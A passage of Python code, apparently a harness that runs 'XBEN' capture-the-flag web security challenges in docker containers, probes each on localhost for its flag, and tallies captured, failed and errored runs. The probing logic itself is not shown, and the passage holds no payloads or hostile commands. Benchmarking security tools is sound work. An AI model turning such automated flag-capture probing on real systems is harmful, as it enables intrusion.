        captured, method = probe(f"http://localhost:{port}", flag, hints=name_hints(cid))
    finally:
        compose(cwd, "down", "-v", timeout=60)
    if captured == flag:
        return {"id": cid, "status": "CAPTURED", "method": method, "flag_ok": True}
    return {"id": cid, "status": "no-capture"}


def select_ids(bench_dir, args):
    if args.ids:
        return args.ids
    ids = sorted(os.path.basename(p) for p in glob.glob(os.path.join(bench_dir, "XBEN-*")))
    out = []
    for cid in ids:
        bj = os.path.join(bench_dir, cid, "benchmark.json")
        try:
            with open(bj) as fh:
                meta = json.load(fh)
        except Exception:
            continue
        lvl = int(meta.get("level") or 0)
        tags = set(t.lower() for t in (meta.get("tags") or []))
        if args.level and lvl != args.level:
            continue
        if args.http_only and (tags & RCE_FAMILY):
            continue
        out.append(cid)
    return out


def main(argv=None):
    ap = argparse.ArgumentParser()
    ap.add_argument("bench_dir")
    ap.add_argument("ids", nargs="*")
    ap.add_argument("--level", type=int, default=0)
    ap.add_argument("--http-only", action="store_true", help="skip the RCE-family classes (engine driver handles those)")
    ap.add_argument("--out", default=None)
    args = ap.parse_args(argv)

    ids = select_ids(args.bench_dir, args)
    out_path = args.out or os.path.join(os.getcwd(), "xben_autosolve_results.jsonl")
    results = []
    with open(out_path, "w") as f:
        for cid in ids:
            try:
                r = solve_one(args.bench_dir, cid)
            except Exception as e:  # one challenge must never kill the whole sweep
                try:
                    compose(os.path.join(args.bench_dir, cid), "down", "-v", timeout=60)
                except Exception:
                    pass
                r = {"id": cid, "status": "error", "err": repr(e)[:160]}
            results.append(r)
            f.write(json.dumps(r) + "\n"); f.flush()
            print(f"[{r['status']:12}] {cid}" + (f"  via {r.get('method')}" if r.get("method") else ""), flush=True)

    cap = [r for r in results if r["status"] == "CAPTURED"]
    nc = [r for r in results if r["status"] == "no-capture"]
    bf = [r for r in results if r["status"] == "build-failed"]
    uf = [r for r in results if r["status"] == "up-failed"]
    er = [r for r in results if r["status"] == "error"]
    ran = len(cap) + len(nc)
    print("\n==== XBEN AUTO-SOLVE TALLY ====", flush=True)
    print(f"attempted={len(results)}  built+ran={ran}  build-failed={len(bf)}  up-failed={len(uf)}  error={len(er)}", flush=True)
    print(f"CAPTURED={len(cap)}/{ran} of cleanly-running (benign auto-probe, fresh per-build flags)", flush=True)
    if cap:
        print("captured:", ", ".join(r["id"] for r in cap), flush=True)
    print(f"results -> {out_path}", flush=True)
    return 0


if __name__ == "__main__":
    sys.exit(main())
